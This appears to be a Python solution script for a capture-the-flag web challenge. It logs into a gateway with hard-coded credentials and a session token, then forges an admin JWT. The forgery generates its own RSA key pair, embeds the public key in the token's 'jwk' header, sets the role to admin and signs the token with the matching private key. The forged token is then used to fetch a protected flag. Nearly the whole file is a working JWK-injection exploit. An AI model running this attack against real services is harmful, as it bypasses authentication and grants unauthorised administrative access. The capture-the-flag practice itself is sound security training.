import requests
import base64
import json
import jwt
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

# --- CẤU HÌNH ---
BASE_URL = "http://gateway.sanchoi.iahn.hanoi.vn:30038"
AUTH_TOKEN = "eyJleHAiOjE3NzU4NzU2NzQsInJvdXRlIjoidGVhbS0xMC05LXdoYXRhYm9yaW5ndGhpbmctMTc3NTg3Mzg2NSJ9.Pq3lcj79e6E2sxnXgZfrLckrDBCsz-v4esZghPISzok"

session = requests.Session()
session.cookies.set("FCTF_Auth_Token", AUTH_TOKEN)

def login():
    login_url = f"{BASE_URL}/login"
    payload = {"username": "member01", "password": "hello2026"}
    try:
        r = session.post(login_url, json=payload)
        if r.status_code == 200:
            return r.json().get("token")
    except: pass
    return None

def get_flag(token):
    url = f"{BASE_URL}/admin/flag"
    headers = {"Authorization": f"Bearer {token}"}
    try:
        r = session.get(url, headers=headers)
        if r.status_code == 200:
            print(f"\n[!!!!] SUCCESS! FLAG: {r.text}")
            return True
        else:
            print(f"[-] Status: {r.status_code}, Body: {r.text[:100]}")
    except: pass
    return False

def attack_jwk_injection(original_token):
    print("\n[*] Đang thử tấn công JWK Injection (Self-signed RSA)...")
    
    # 1. Tạo cặp khóa RSA mới
    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    public_key = private_key.public_key()
    
    # 2. Lấy các thông số của Public Key (n, e)
    numbers = public_key.public_numbers()
    def to_base64url(val):
        length = (val.bit_length() + 7) // 8
        b = val.to_bytes(length, 'big')
        return base64.urlsafe_b64encode(b).decode('utf-8').replace('=', '')

    jwk = {
        "kty": "RSA",
        "use": "sig",
        "n": to_base64url(numbers.n),
        "e": to_base64url(numbers.e),
        "alg": "RS256"
    }

    # 3. Tạo Payload mới
    # Giải mã payload cũ để lấy cấu trúc iat/exp
    decoded = jwt.decode(original_token, options={"verify_signature": False})
    payload = decoded.copy()
    payload["role"] = "admin"
    
    # 4. Ký bằng Private Key chúng ta vừa tạo và nhúng Public Key vào Header
    # Một số server kiểm tra 'jwk' header thay vì kid
    headers = {
        "alg": "RS256",
        "typ": "JWT",
        "jwk": jwk
    }
    
    forged_token = jwt.encode(payload, private_key, algorithm="RS256", headers=headers)
    return forged_token

if __name__ == "__main__":
    token = login()
    if token:
        # Thử JWK Injection
        forged = attack_jwk_injection(token)
        get_flag(forged)
